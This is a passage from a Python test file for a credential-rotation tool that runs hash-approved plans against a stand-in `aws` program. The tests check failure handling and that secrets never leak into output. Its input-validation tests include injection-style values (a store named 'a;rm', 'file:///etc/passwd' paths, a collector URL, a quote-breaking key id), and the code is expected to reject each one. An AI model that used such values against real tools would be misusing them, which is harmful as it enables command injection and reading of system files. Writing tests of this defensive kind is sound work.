"""Rotation: a plan a person approves by its hash, run through a stand-in for the `aws` program.

The stand-in is a real program on the path, so the pipes between programs are real. Its new
secret is a planted string: no test may ever find it in anything keylineage prints or writes.
"""

from __future__ import annotations

import ast
import fcntl
import json
import os
import os as system
import re
import shlex
import signal
import stat
import subprocess
import sys
import threading
import time as clock
from dataclasses import replace
from pathlib import Path

import pytest
from fake_aws import NEW_KEY, SECRET

from keylineage.cli import main
from keylineage.rotate import aws_iam, guard, http, recipes, stores
from keylineage.rotate import run as rotate_run
from keylineage.rotate.plan import (
    MAX_STEPS,
    TOOLS,
    Plan,
    PlanError,
    Step,
    capturable,
    fill,
    from_document,
    named,
    other_key,
    render,
)
from keylineage.rotate.run import StepResult, execute, run_pipeline, succeeded
from keylineage.scan import scan, to_json

OLD = "AKIAOLDOLDOLDOLDOLD1"
USER = "svc-rag"


class Aws:
    def __init__(self, state: Path) -> None:
        self.state = state

    def keys(self) -> dict[str, str]:
        return json.loads((self.state / "keys.json").read_text())

    def set_keys(self, keys: dict[str, str]) -> None:
        (self.state / "keys.json").write_text(json.dumps(keys))

    def store(self, name: str) -> str | None:
        path = self.state / "stores" / name.replace("/", "__")
        return path.read_text() if path.exists() else None

    def calls(self) -> list[list[str]]:
        log = self.state / "log"
        return [json.loads(line) for line in log.read_text().splitlines()] if log.exists() else []

    def commands(self) -> list[str]:
        return [" ".join(call[:2]) for call in self.calls()]

    def fail(self, *commands: str) -> None:
        (self.state / "fail").write_text(" ".join(commands))

    def land_then_fail(self, how: str = "") -> None:
        """Make `put-secret-value` write the value and then end with an error, or hang (`how`), as a lost answer does."""
        (self.state / "land-then-fail").write_text(how)


@pytest.fixture
def aws(tmp_path: Path, monkeypatch) -> Aws:
    state = tmp_path / "aws-state"
    (state / "stores").mkdir(parents=True)
    (state / "stores" / "prod__rag__aws").write_text(
        '{"access_key_id": "old", "secret_access_key": "old-secret"}'
    )
    (state / "stores" / "prod__batch__aws").write_text("old")
    (state / "keys.json").write_text(json.dumps({OLD: "Active"}))
    program = tmp_path / "bin" / "aws"
    program.parent.mkdir()
    program.write_text(
        f'#!/bin/sh\nexec {sys.executable} {Path(__file__).parent / "fake_aws.py"} "$@"\n'
    )
    program.chmod(program.stat().st_mode | stat.S_IXUSR)
    monkeypatch.setenv("PATH", f"{program.parent}{os.pathsep}/usr/bin{os.pathsep}/bin")
    monkeypatch.setenv("FAKE_AWS", str(state))
    return Aws(state)


def make_plan(tmp_path: Path, capfd, *extra: str) -> tuple[str, str, str]:
    """Run `rotate plan`; give the plan file, its hash, and what was printed."""
    path = tmp_path / "plan.json"
    assert (
        main(
            [
                "rotate",
                "plan",
                "aws-iam-key",
                "--user",
                USER,
                "--old-key",
                OLD,
                "--out",
                str(path),
                *extra,
            ]
        )
        == 0
    )
    printed = capfd.readouterr().out
    return str(path), printed.strip().splitlines()[-1].removeprefix("plan hash: "), printed


INTRODUCE = ("--store", "prod/rag/aws", "--store", "prod/batch/aws")
# The id of a secret's current version in the stand-in aws, before a write and after one (`list-secret-version-ids`).
VERSION_0, VERSION_1 = "0" * 32, "0" * 31 + "1"


# --- The whole change, through real pipes ------------------------------------------------------------


def test_introduce_puts_the_new_key_in_every_store_and_never_shows_its_secret(aws, tmp_path, capfd):
    path, plan_hash, printed = make_plan(
        tmp_path,
        capfd,
        *INTRODUCE,
        "--id-field",
        "AWS_ACCESS_KEY_ID",
        "--secret-field",
        "AWS_SECRET_ACCESS_KEY",
    )

    assert main(["rotate", "apply", path, "--approve", plan_hash]) == 0
    captured = capfd.readouterr()

    assert captured.out == (
        f"ok       aws-secret-version-before-1 [read]: {VERSION_0}\n"
        f"ok       aws-secret-version-before-2 [read]: {VERSION_0}\n"
        "ok       who [read]: arn:aws:iam::123456789012:user/operator\n"
        f"ok       only-the-old-key [read]: {OLD}\n"
        "ok       create-and-store [create]\n"
        f"ok       aws-secret-version-after-1 [read]: {VERSION_1}\n"
        f"ok       new-key-id [read]: {NEW_KEY}\n"
        "ok       copy-to-store-2 [write]\n"
        f"ok       aws-secret-version-after-2 [read]: {VERSION_1}\n"
    )
    assert json.loads(aws.store("prod/rag/aws")) == {
        "AWS_ACCESS_KEY_ID": NEW_KEY,
        "AWS_SECRET_ACCESS_KEY": SECRET,
    }
    assert json.loads(aws.store("prod/batch/aws")) == json.loads(aws.store("prod/rag/aws"))
    # The old key is untouched: both work until the retire phase.
    assert aws.keys() == {OLD: "Active", NEW_KEY: "Active"}
    # The secret went from one program to the other. keylineage printed and wrote none of it.
    for text in (captured.out, captured.err, printed, Path(path).read_text()):
        assert SECRET not in text
    assert all(SECRET not in " ".join(call) for call in aws.calls())
    assert all("file:///dev/stdin" in call for call in aws.calls() if call[1] == "put-secret-value")


def _cut_short_on_the_fifth_step(monkeypatch, how) -> None:
    real = rotate_run.run_pipeline
    seen: list[int] = []

    def run(*args, **kwargs):
        seen.append(1)
        if len(seen) == 5:
            how()
        return real(*args, **kwargs)

    monkeypatch.setattr(rotate_run, "run_pipeline", run)


def _interrupt() -> None:
    raise KeyboardInterrupt


@pytest.mark.parametrize(
    "how",
    [
        _interrupt,
        lambda: os.kill(os.getpid(), signal.SIGTERM),
        lambda: os.kill(os.getpid(), signal.SIGHUP),
    ],
    ids=["sigint", "sigterm", "sighup"],
)
def test_a_run_cut_short_still_logs_and_reports_the_steps_that_finished(
    aws, tmp_path, capfd, monkeypatch, how
):
    path, plan_hash, _ = make_plan(tmp_path, capfd, *INTRODUCE)
    before = signal.getsignal(signal.SIGTERM)
    _cut_short_on_the_fifth_step(monkeypatch, how)

    assert main(["rotate", "apply", path, "--approve", plan_hash]) == 130
    captured = capfd.readouterr()

    assert captured.out.startswith("ok       aws-secret-version-before-1 [read]")
    assert "interrupted" in captured.err
    lines = [json.loads(line) for line in Path(path + ".log").read_text().splitlines()]
    assert [line["step"] for line in lines] == ["aws-secret-version-before-1", "aws-secret-version-before-2", "who", "only-the-old-key"]  # fmt: skip
    assert all(line["status"] == "ok" for line in lines)
    assert SECRET not in captured.out + captured.err + Path(path + ".log").read_text()
    assert signal.getsignal(signal.SIGTERM) is before


def test_a_run_ended_by_an_uncaught_error_still_logs_the_steps_that_finished(
    aws, tmp_path, capfd, monkeypatch
):
    path, plan_hash, _ = make_plan(tmp_path, capfd, *INTRODUCE)

    def boom() -> None:
        raise RuntimeError("boom")

    _cut_short_on_the_fifth_step(monkeypatch, boom)

    with pytest.raises(RuntimeError):
        main(["rotate", "apply", path, "--approve", plan_hash])

    lines = [json.loads(line) for line in Path(path + ".log").read_text().splitlines()]
    assert [line["step"] for line in lines] == ["aws-secret-version-before-1", "aws-secret-version-before-2", "who", "only-the-old-key"]  # fmt: skip


def test_a_run_off_the_main_thread_still_runs(aws, tmp_path, capfd):
    path, plan_hash, _ = make_plan(tmp_path, capfd, *INTRODUCE)
    codes: list[int] = []
    worker = threading.Thread(
        target=lambda: codes.append(main(["rotate", "apply", path, "--approve", plan_hash]))
    )
    worker.start()
    worker.join()
    assert codes == [0]


def test_nothing_runs_without_the_plans_own_hash(aws, tmp_path, capfd):
    path, plan_hash, _ = make_plan(tmp_path, capfd, *INTRODUCE)

    for approval in ("", "0" * 64, plan_hash[:-1], plan_hash.upper()):
        assert main(["rotate", "apply", path, "--approve", approval]) == 1
        assert (
            capfd.readouterr().err == f"keylineage: not approved: this plan's hash is {plan_hash}\n"
        )
    assert aws.calls() == []


def test_a_plan_edited_after_it_was_made_is_refused_even_with_its_old_hash(aws, tmp_path, capfd):
    path, plan_hash, _ = make_plan(tmp_path, capfd, *INTRODUCE)
    document = json.loads(Path(path).read_text())
    create = next(step for step in document["steps"] if step["id"] == "create-and-store")
    create["pipeline"][3][4] = "someone/elses/secret"
    Path(path).write_text(json.dumps(document))

    for command in (["rotate", "apply", path, "--approve", plan_hash], ["rotate", "check", path]):
        assert main(command) == 1
        assert "it was changed after it was made" in capfd.readouterr().err
    assert aws.calls() == []


def test_a_check_runs_the_reads_and_changes_nothing(aws, tmp_path, capfd):
    path, _, _ = make_plan(tmp_path, capfd, *INTRODUCE)

    assert main(["rotate", "check", path]) == 0
    out = capfd.readouterr().out

    assert out == (
        f"ok       aws-secret-version-before-1 [read]: {VERSION_0}\n"
        f"ok       aws-secret-version-before-2 [read]: {VERSION_0}\n"
        "ok       who [read]: arn:aws:iam::123456789012:user/operator\n"
        f"ok       only-the-old-key [read]: {OLD}\n"
        "not-run  create-and-store [create] (a check changes nothing)\n"
        "not-run  aws-secret-version-after-1 [read] (it follows a change, which a check does not make)\n"
        # Nothing was made, so there is no second key to look for.
        "not-run  new-key-id [read] (it follows a change, which a check does not make)\n"
        "not-run  copy-to-store-2 [write] (a check changes nothing)\n"
        "not-run  aws-secret-version-after-2 [read] (it follows a change, which a check does not make)\n"
    )
    assert aws.commands() == ["secretsmanager list-secret-version-ids"] * 2 + ["sts get-caller-identity", "iam list-access-keys"]  # fmt: skip
    assert aws.keys() == {OLD: "Active"}


def test_a_user_with_no_free_key_slot_stops_before_anything_is_made(aws, tmp_path, capfd):
    aws.set_keys({OLD: "Active", "AKIASOMEOTHERKEY0003": "Active"})
    path, plan_hash, _ = make_plan(tmp_path, capfd, *INTRODUCE)

    assert main(["rotate", "apply", path, "--approve", plan_hash]) == 1
    out = capfd.readouterr().out

    assert f"failed   only-the-old-key [read]: {OLD},AKIASOMEOTHERKEY0003 (expected {OLD})\n" in out
    assert "not-run  create-and-store [create] (an earlier step failed)\n" in out
    assert "iam create-access-key" not in aws.commands()
    assert aws.store("prod/rag/aws").startswith('{"access_key_id": "old"')


def test_a_key_that_could_not_be_stored_is_deleted_again_and_its_secret_is_not_in_the_error(
    aws, tmp_path, capfd
):
    aws.fail("put-secret-value")
    path, plan_hash, _ = make_plan(tmp_path, capfd, *INTRODUCE)

    assert main(["rotate", "apply", path, "--approve", plan_hash]) == 1
    captured = capfd.readouterr()

    # The write was answered with an error, and the secret's current version is still the one read before it.
    assert captured.out == (
        f"ok       aws-secret-version-before-1 [read]: {VERSION_0}\n"
        f"ok       aws-secret-version-before-2 [read]: {VERSION_0}\n"
        "ok       who [read]: arn:aws:iam::123456789012:user/operator\n"
        f"ok       only-the-old-key [read]: {OLD}\n"
        "failed   create-and-store [create] (aws secretsmanager failed (exit code 254): the store may now hold the new value; AWS answered with an error and says the secret was not written: it keeps the old key, and the new one is deleted)\n"
        f"failed   create-and-store/asked/aws-secret-version-after-1 [read]: {VERSION_0} (unchanged: it is still {VERSION_0} (kept as sm_version_1))\n"
        f"ok       create-and-store/undo/find-the-new-key [read]: {NEW_KEY}\n"
        "ok       create-and-store/undo/delete-the-new-key [delete]\n"
        "not-run  aws-secret-version-after-1 [read] (an earlier step failed)\n"
        "not-run  new-key-id [read] (an earlier step failed)\n"
        "not-run  copy-to-store-2 [write] (an earlier step failed)\n"
        "not-run  aws-secret-version-after-2 [read] (an earlier step failed)\n"
    )
    # The stand-in printed the secret to both its outputs when it failed. None of that was kept.
    assert SECRET not in captured.out + captured.err
    assert aws.keys() == {OLD: "Active"}
    assert aws.store("prod/rag/aws").startswith('{"access_key_id": "old"')


def test_a_write_that_landed_and_then_failed_is_kept_and_the_run_goes_on(aws, tmp_path, capfd):
    # Secrets Manager holds the new version as `AWSCURRENT` whatever the answer said: deleting the key just made would
    # leave every reader a key that no longer works (#42). The version read after the write says it landed.
    aws.land_then_fail()
    path, plan_hash, _ = make_plan(tmp_path, capfd, *INTRODUCE)

    assert main(["rotate", "apply", path, "--approve", plan_hash]) == 0
    captured = capfd.readouterr()

    assert (
        "ok       create-and-store [create] (aws secretsmanager failed (exit code 255): the store may now hold the new value; "
        "AWS says the secret was written since the plan read it: it holds the new key, which is kept)\n"
    ) in captured.out
    assert "delete-the-new-key" not in captured.out and "iam delete-access-key" not in aws.commands()  # fmt: skip
    assert aws.keys() == {OLD: "Active", NEW_KEY: "Active"}
    assert SECRET not in captured.out + captured.err


def test_a_write_that_landed_and_gave_no_answer_in_time_is_kept_too(
    aws, tmp_path, capfd, monkeypatch
):
    monkeypatch.setattr(rotate_run, "STEP_TIMEOUT_SECONDS", 0.5)
    aws.land_then_fail("hang")
    path, plan_hash, _ = make_plan(tmp_path, capfd, *INTRODUCE)

    assert main(["rotate", "apply", path, "--approve", plan_hash]) == 0
    out = capfd.readouterr().out

    assert "aws gave no answer in 0.5 seconds: the store may now hold the new value; AWS says the secret was written" in out  # fmt: skip
    assert "iam delete-access-key" not in aws.commands()
    assert aws.keys() == {OLD: "Active", NEW_KEY: "Active"}


def test_a_plan_made_before_the_version_reads_still_deletes_a_key_whose_write_was_refused(
    aws, tmp_path, capfd
):
    # No read says whether the write landed: it is undone as it was before (the plan has no `aws-secret-version-` step).
    aws.fail("put-secret-value")
    old = aws_iam.plan(USER, OLD, stores=["prod/rag/aws", "prod/batch/aws"])
    path = tmp_path / "old-plan.json"
    path.write_text(json.dumps(old.document()))

    assert main(["rotate", "apply", str(path), "--approve", old.hash]) == 1
    out = capfd.readouterr().out

    assert "failed   create-and-store [create] (aws secretsmanager failed (exit code 254))\n" in out
    assert "ok       create-and-store/undo/delete-the-new-key [delete]\n" in out
    assert aws.keys() == {OLD: "Active"}


def test_a_key_that_could_not_be_made_is_never_stored_as_an_empty_value(aws, tmp_path, capfd):
    aws.fail("create-access-key")
    path, plan_hash, _ = make_plan(tmp_path, capfd, *INTRODUCE)

    assert main(["rotate", "apply", path, "--approve", plan_hash]) == 1
    captured = capfd.readouterr()

    # Taken to have made nothing, and its undo finds "the other key", which could be another's: no undo, and the
    # command that looks.
    assert (
        f"failed   create-and-store [create] (aws iam failed (exit code 254): {rotate_run.NOTHING_MADE}; "
        "nothing is undone: look with aws iam list-access-keys --user-name"
    ) in captured.out
    # The storing program was never started, so the old value is still there.
    assert "secretsmanager put-secret-value" not in aws.commands()
    assert aws.store("prod/rag/aws").startswith('{"access_key_id": "old"')
    # The program that makes the key failed: the undo is not run.
    assert "create-and-store/undo/" not in captured.out
    assert aws.commands()[-1] == "iam create-access-key"
    assert "iam delete-access-key" not in aws.commands()
    assert SECRET not in captured.out + captured.err


def test_a_copy_that_fails_leaves_the_first_store_and_both_keys_as_they_are(aws, tmp_path, capfd):
    aws.fail("get-secret-value")
    path, plan_hash, _ = make_plan(tmp_path, capfd, *INTRODUCE)

    assert main(["rotate", "apply", path, "--approve", plan_hash]) == 1
    out = capfd.readouterr().out

    assert "ok       create-and-store [create]\n" in out
    assert (
        f"failed   copy-to-store-2 [write] (aws secretsmanager failed (exit code 254): {rotate_run.NOTHING_MADE})\n"
        in out
    )
    # The new key's id was shown before the copy failed: the retire phase needs it (the review of 2026-11-29).
    assert out.index(f"ok       new-key-id [read]: {NEW_KEY}\n") < out.index(
        "failed   copy-to-store-2"
    )
    assert json.loads(aws.store("prod/rag/aws"))["access_key_id"] == NEW_KEY
    assert aws.store("prod/batch/aws") == "old" and aws.keys() == {OLD: "Active", NEW_KEY: "Active"}
    assert SECRET not in out


def test_retire_shows_when_each_key_was_used_and_switches_the_old_one_off(aws, tmp_path, capfd):
    aws.set_keys({OLD: "Active", NEW_KEY: "Active"})
    path, plan_hash, printed = make_plan(tmp_path, capfd, "--phase", "retire", "--new-key", NEW_KEY)

    assert "--status Inactive" in printed and "switches it back on" in printed
    assert main(["rotate", "check", path]) == 0
    assert aws.keys() == {OLD: "Active", NEW_KEY: "Active"}
    capfd.readouterr()

    assert main(["rotate", "apply", path, "--approve", plan_hash]) == 0
    assert capfd.readouterr().out == (
        "ok       who [read]: arn:aws:iam::123456789012:user/operator\n"
        f"ok       both-keys [read]: {NEW_KEY},{OLD}\n"
        "ok       new-key-last-used [read]: None\n"
        "ok       old-key-last-used [read]: 2026-11-20T10:00:00+00:00\n"
        "ok       switch-off-the-old-key [disable]\n"
    )
    assert aws.keys() == {OLD: "Inactive", NEW_KEY: "Active"}


def test_remove_deletes_the_old_key_only_once_it_is_switched_off(aws, tmp_path, capfd):
    aws.set_keys({OLD: "Active", NEW_KEY: "Active"})
    path, plan_hash, _ = make_plan(tmp_path, capfd, "--phase", "remove")

    assert main(["rotate", "apply", path, "--approve", plan_hash]) == 1
    assert "failed   old-key-is-off [read]: Active (expected Inactive)\n" in capfd.readouterr().out
    assert aws.keys() == {OLD: "Active", NEW_KEY: "Active"}

    aws.set_keys({OLD: "Inactive", NEW_KEY: "Active"})
    assert main(["rotate", "apply", path, "--approve", plan_hash]) == 0
    assert aws.keys() == {NEW_KEY: "Active"}

    assert main(["rotate", "apply", path, "--approve", plan_hash]) == 1
    assert "failed   old-key-is-off [read]: None (expected Inactive)\n" in capfd.readouterr().out


# --- The plan as a document ------------------------------------------------------------------------


def test_the_printed_plan_shows_every_command_and_ends_with_its_hash(tmp_path, capfd):
    path, plan_hash, printed = make_plan(tmp_path, capfd, *INTRODUCE)
    document = json.loads(Path(path).read_text())
    plan = from_document(document)
    # The recipe's own steps, with the current version of each Secrets Manager secret read before and after its write.
    own = aws_iam.plan(USER, OLD, stores=["prod/rag/aws", "prod/batch/aws"])
    assert [s.id for s in plan.steps if not s.id.startswith("aws-secret-version-")] == [s.id for s in own.steps]  # fmt: skip

    # Given no graph, it says what was not checked, over the hash and no part of the plan.
    assert printed == render(plan, [guard.NOT_CHECKED]) and plan_hash == plan.hash
    assert len(plan_hash) == 64
    assert printed.startswith(
        "aws-iam-key: introduce\n  id_field = access_key_id\n  old_key = AKIAOLDOLDOLDOLDOLD1\n"
    )
    assert (
        "5. [create] Make a second access key for svc-rag and put it in aws-sm:prod/rag/aws\n"
        in printed
    )
    assert (
        "    aws iam create-access-key --user-name svc-rag --query "
        "'{access_key_id: AccessKey.AccessKeyId, secret_access_key: AccessKey.SecretAccessKey}' --output json |\n"
        "      grep . |\n"
        "      tr -d '\\n' |\n"
        "      aws secretsmanager put-secret-value --secret-id prod/rag/aws --secret-string file:///dev/stdin\n"
        "    carries a secret: the programs are joined directly; keylineage reads and prints nothing of it\n"
    ) in printed
    assert "    must print exactly: AKIAOLDOLDOLDOLDOLD1\n" in printed
    assert (
        "    if this fails, 2: [delete] Delete that key: its secret was never kept anywhere\n"
        in printed
    )
    assert "        its output is kept as <<orphan_key>>\n" in printed
    document = json.loads(Path(path).read_text())
    assert document["$keylineage"] == "rotation-plan" and document["hash"] == plan_hash
    assert from_document(document) == plan
    assert "    its output is kept as <<sm_version_1>>\n" in printed


def test_without_out_the_plan_is_only_printed(tmp_path, capfd, monkeypatch):
    monkeypatch.chdir(tmp_path)
    assert (
        main(["rotate", "plan", "aws-iam-key", "--user", USER, "--old-key", OLD, "--store", "s"])
        == 0
    )
    assert "plan hash: " in capfd.readouterr().out and list(tmp_path.iterdir()) == []


def test_any_change_to_what_would_run_changes_the_hash():
    base = dict(user=USER, old_key=OLD, stores=["a", "b"])
    hashes = {
        aws_iam.plan(**base).hash,
        aws_iam.plan(**base | {"user": "svc-other"}).hash,
        aws_iam.plan(**base | {"old_key": "AKIAOLDOLDOLDOLDOLD9"}).hash,
        aws_iam.plan(**base | {"stores": ["a"]}).hash,
        aws_iam.plan(**base | {"stores": ["b", "a"]}).hash,
        aws_iam.plan(**base, id_field="id").hash,
        aws_iam.plan(**base, secret_field="secret").hash,
        aws_iam.plan(USER, OLD, "retire", new_key=NEW_KEY).hash,
        aws_iam.plan(USER, OLD, "remove").hash,
    }

    assert len(hashes) == 9
    assert aws_iam.plan(**base).hash == aws_iam.plan(**base).hash


@pytest.mark.parametrize(
    ("arguments", "message"),
    [
        (dict(user="svc rag"), "user must be an IAM user name"),
        (dict(user="a/b"), "user must be an IAM user name"),
        (dict(user="a'b"), "user must be an IAM user name"),
        (dict(user=""), "user must be an IAM user name"),
        (dict(user="x" * 65), "user must be an IAM user name"),
        (dict(old_key="akiaoldoldoldoldold1"), "old-key must be an access key id"),
        (dict(old_key="AKIA'] | [0"), "old-key must be an access key id"),
        (dict(old_key="AKIASHORT"), "old-key must be an access key id"),
        (dict(phase="rotate"), "phase must be one of introduce, retire, remove"),
        (dict(stores=[]), "give one or more distinct stores"),
        (dict(stores=["a", "a"]), "give one or more distinct stores"),
        (dict(stores=["a", "aws-sm:a"]), "give one or more distinct stores"),
        (
            dict(stores=["--secret-binary"]),
            "a store is aws-sm:SECRET_ID, aws-ssm:NAME, azure-kv:VAULT/NAME, databricks:SCOPE/KEY, gcp-sm:PROJECT/NAME, gh-secret:HOST/OWNER/REPO:NAME or vault:[MOUNT]KEY#FIELD, written plainly",
        ),
        (
            dict(stores=["a b"]),
            "a store is aws-sm:SECRET_ID, aws-ssm:NAME, azure-kv:VAULT/NAME, databricks:SCOPE/KEY, gcp-sm:PROJECT/NAME, gh-secret:HOST/OWNER/REPO:NAME or vault:[MOUNT]KEY#FIELD",
        ),
        (
            dict(stores=["a;rm"]),
            "a store is aws-sm:SECRET_ID, aws-ssm:NAME, azure-kv:VAULT/NAME, databricks:SCOPE/KEY, gcp-sm:PROJECT/NAME, gh-secret:HOST/OWNER/REPO:NAME or vault:[MOUNT]KEY#FIELD",
        ),
        (
            dict(stores=[""]),
            "a store is aws-sm:SECRET_ID, aws-ssm:NAME, azure-kv:VAULT/NAME, databricks:SCOPE/KEY, gcp-sm:PROJECT/NAME, gh-secret:HOST/OWNER/REPO:NAME or vault:[MOUNT]KEY#FIELD",
        ),
        (
            dict(stores=["azure-kv:vault-without-a-name"]),
            "a store is aws-sm:SECRET_ID, aws-ssm:NAME, azure-kv:VAULT/NAME, databricks:SCOPE/KEY, gcp-sm:PROJECT/NAME, gh-secret:HOST/OWNER/REPO:NAME or vault:[MOUNT]KEY#FIELD",
        ),
        (
            dict(stores=["azure-kv:kv/under_score"]),
            "a store is aws-sm:SECRET_ID, aws-ssm:NAME, azure-kv:VAULT/NAME, databricks:SCOPE/KEY, gcp-sm:PROJECT/NAME, gh-secret:HOST/OWNER/REPO:NAME or vault:[MOUNT]KEY#FIELD",
        ),
        (
            dict(stores=["azure-kv:-kv/name"]),
            "a store is aws-sm:SECRET_ID, aws-ssm:NAME, azure-kv:VAULT/NAME, databricks:SCOPE/KEY, gcp-sm:PROJECT/NAME, gh-secret:HOST/OWNER/REPO:NAME or vault:[MOUNT]KEY#FIELD",
        ),
        (
            dict(stores=["azure-kv:kv-prod/-name"]),
            "a store is aws-sm:SECRET_ID, aws-ssm:NAME, azure-kv:VAULT/NAME, databricks:SCOPE/KEY, gcp-sm:PROJECT/NAME, gh-secret:HOST/OWNER/REPO:NAME or vault:[MOUNT]KEY#FIELD",
        ),
        (
            dict(stores=["azure-kv:kv-prod/a/b"]),
            "a store is aws-sm:SECRET_ID, aws-ssm:NAME, azure-kv:VAULT/NAME, databricks:SCOPE/KEY, gcp-sm:PROJECT/NAME, gh-secret:HOST/OWNER/REPO:NAME or vault:[MOUNT]KEY#FIELD",
        ),
        (dict(id_field="a-b"), "id-field and secret-field must be two different plain field names"),
        (dict(id_field="x", secret_field="x"), "id-field and secret-field must be two different"),
        (dict(secret_field="a, b: c"), "id-field and secret-field must be two different"),
        (dict(secret_field="1x"), "id-field and secret-field must be two different"),
        (dict(phase="retire"), "retire needs new-key"),
        (dict(phase="retire", new_key=OLD), "retire needs new-key"),
        (dict(phase="retire", new_key="nope"), "retire needs new-key"),
    ],
)
def test_names_that_are_not_plain_never_reach_a_command_line(arguments, message):
    base = dict(user=USER, old_key=OLD, stores=["prod/rag/aws"])
    with pytest.raises(PlanError) as caught:
        aws_iam.plan(**base | arguments)

    assert message in str(caught.value)


def test_a_bad_name_on_the_command_line_is_an_error_message(capfd):
    assert (
        main(
            ["rotate", "plan", "aws-iam-key", "--user", "svc rag", "--old-key", OLD, "--store", "s"]
        )
        == 1
    )
    assert capfd.readouterr().err == "keylineage: user must be an IAM user name\n"


def test_an_arn_and_a_secret_under_a_path_are_accepted_as_stores():
    arn = "arn:aws:secretsmanager:eu-west-1:123456789012:secret:prod/rag-AbCdEf"
    plan = aws_iam.plan(USER, OLD, stores=[arn, "prod/x+y=z@w.v"])

    assert plan.steps[2].pipeline[3][4] == arn
    assert dict(plan.inputs)["stores"] == f"aws-sm:{arn}, aws-sm:prod/x+y=z@w.v"
    # Said with its kind or without, a Secrets Manager secret is the same store.
    assert (
        aws_iam.plan(USER, OLD, stores=[f"aws-sm:{arn}"]).steps[2]
        == aws_iam.plan(USER, OLD, stores=[arn]).steps[2]
    )


@pytest.mark.parametrize(
    "spec",
    [
        "vault:secret/app",
        "gcp-sm:projects/p/secrets/s",
        "file:///etc/passwd",
        "fileb:///etc/passwd",
        "aws-sm:file:///etc/passwd",
        "https://collector.example.net/x",
        "aws-sm:x:y",
    ],
)
def test_a_store_of_a_kind_no_recipe_writes_or_an_id_the_aws_tool_would_read_as_a_file_is_refused(
    spec,
):
    # Not taken for a Secrets Manager id: `file://` is a file the aws tool reads and sends as the id (the review of 2026-11-29).
    with pytest.raises(PlanError, match="a store is aws-sm:SECRET_ID"):
        aws_iam.plan(USER, OLD, stores=[spec])


READ = (("aws", "sts", "get-caller-identity"),)


@pytest.mark.parametrize(
    ("fields", "message"),
    [
        (dict(id="Bad Id"), "is not a plain name"),
        (dict(id=""), "is not a plain name"),
        (dict(effect="destroy"), "effect must be one of read, create, write, disable, delete"),
        (dict(says=""), "says must be one short line"),
        (dict(says="two\nlines"), "says must be one short line"),
        (dict(says="x" * 201), "says must be one short line"),
        (dict(pipeline=()), "every command needs a program"),
        (dict(pipeline=((),)), "every command needs a program"),
        (dict(pipeline=(("aws", ""),)), "every command needs a program"),
        (dict(pipeline=(("aws", 7),)), "every command needs a program"),
        (dict(pipeline=(("aws", "x" * 4097),)), "every command needs a program"),
        (dict(pipeline=(("a",), ("b",))), "commands are joined only to carry a secret"),
        (dict(carries_secret=True), "commands are joined only to carry a secret"),
        (
            dict(pipeline=(("a",), ("b",)), carries_secret=True),
            "only a create or write step carries a secret",
        ),
        (dict(effect="delete", expect="x"), "only a read step checks or keeps its output"),
        (dict(effect="delete", matches="x"), "only a read step checks or keeps its output"),
        (dict(effect="disable", capture="x"), "only a read step checks or keeps its output"),
        (dict(capture="Not Plain"), "capture must be a plain name"),
        (dict(matches="(unclosed"), "matches is not a pattern"),
        (
            dict(
                undo=(Step("u", "undo", "read", READ, undo=(Step("v", "deeper", "read", READ),)),)
            ),
            "an undo step has no undo of its own",
        ),
    ],
)
def test_a_step_that_breaks_a_rule_cannot_be_made(fields, message):
    base = dict(id="s", says="say", effect="read", pipeline=READ)
    with pytest.raises(PlanError) as caught:
        Step(**base | fields)

    assert message in str(caught.value)


def test_a_plan_needs_plain_names_some_steps_and_no_repeated_ids():
    step = Step("s", "say", "read", READ)
    for arguments in (("Bad Name", "p", (), (step,)), ("r", "", (), (step,))):
        with pytest.raises(PlanError, match="plain recipe name and phase"):
            Plan(*arguments)
    with pytest.raises(PlanError, match="between 1 and 64 steps"):
        Plan("r", "p", (), ())
    with pytest.raises(PlanError, match="between 1 and 64 steps"):
        Plan("r", "p", (), tuple(Step(f"s{i}", "say", "read", READ) for i in range(MAX_STEPS + 1)))
    with pytest.raises(PlanError, match="two steps share an id"):
        Plan("r", "p", (), (step, step))
    assert (
        len(
            Plan(
                "r", "p", (), tuple(Step(f"s{i}", "say", "read", READ) for i in range(MAX_STEPS))
            ).steps
        )
        == MAX_STEPS
    )


def good_document() -> dict:
    return aws_iam.plan(USER, OLD, stores=["a"]).document()


@pytest.mark.parametrize(
    ("change", "message"),
    [
        (lambda d: [], "this is not a keylineage rotation plan"),
        (lambda d: d | {"$keylineage": "graph"}, "this is not a keylineage rotation plan"),
        (lambda d: d | {"schema": "2.0"}, "the plan has schema '2.0'"),
        (lambda d: d | {"inputs": []}, "the plan is not as keylineage writes it"),
        (lambda d: d | {"inputs": {"a": 1}}, "the plan is not as keylineage writes it"),
        (lambda d: d | {"steps": {}}, "the plan is not as keylineage writes it"),
        (lambda d: d | {"recipe": 7}, "the plan is not as keylineage writes it"),
        (lambda d: d | {"phase": None}, "the plan is not as keylineage writes it"),
        (lambda d: d | {"steps": ["x"]}, "a step is not as keylineage writes it"),
        (
            lambda d: d | {"steps": [d["steps"][0] | {"shell": "sh -c x"}]},
            "a step has an unknown field 'shell'",
        ),
        (
            lambda d: d | {"steps": [d["steps"][0] | {"pipeline": "aws"}]},
            "a step's commands are not as keylineage writes them",
        ),
        (
            lambda d: d | {"steps": [d["steps"][0] | {"pipeline": ["aws"]}]},
            "a step's commands are not as keylineage writes them",
        ),
        (
            lambda d: d | {"steps": [d["steps"][0] | {"undo": "x"}]},
            "a step's commands are not as keylineage writes them",
        ),
        (
            lambda d: d | {"steps": [d["steps"][0] | {"says": 3}]},
            "a step's fields are not as keylineage writes them",
        ),
        (
            lambda d: d | {"steps": [d["steps"][0] | {"carries_secret": "yes"}]},
            "a step's fields are not as keylineage writes them",
        ),
        (
            lambda d: d | {"steps": [d["steps"][0] | {"expect": 5}]},
            "a step's fields are not as keylineage writes them",
        ),
        (lambda d: d | {"steps": [d["steps"][0] | {"effect": "destroy"}]}, "effect must be one of"),
        (lambda d: d | {"hash": "0" * 64}, "it was changed after it was made"),
        (lambda d: {k: v for k, v in d.items() if k != "hash"}, "it was changed after it was made"),
        (lambda d: d | {"steps": d["steps"][:-1]}, "it was changed after it was made"),
        (
            lambda d: d | {"inputs": d["inputs"] | {"user": "someone-else"}},
            "it was changed after it was made",
        ),
    ],
)
def test_a_plan_file_that_is_not_what_keylineage_wrote_is_refused(change, message, tmp_path, capfd):
    document = change(good_document())
    with pytest.raises(PlanError) as caught:
        from_document(document)
    assert message in str(caught.value)

    path = tmp_path / "plan.json"
    path.write_text(json.dumps(document))
    assert main(["rotate", "check", str(path)]) == 1
    assert message in capfd.readouterr().err


def test_every_phases_plan_survives_being_written_and_read():
    for plan in (
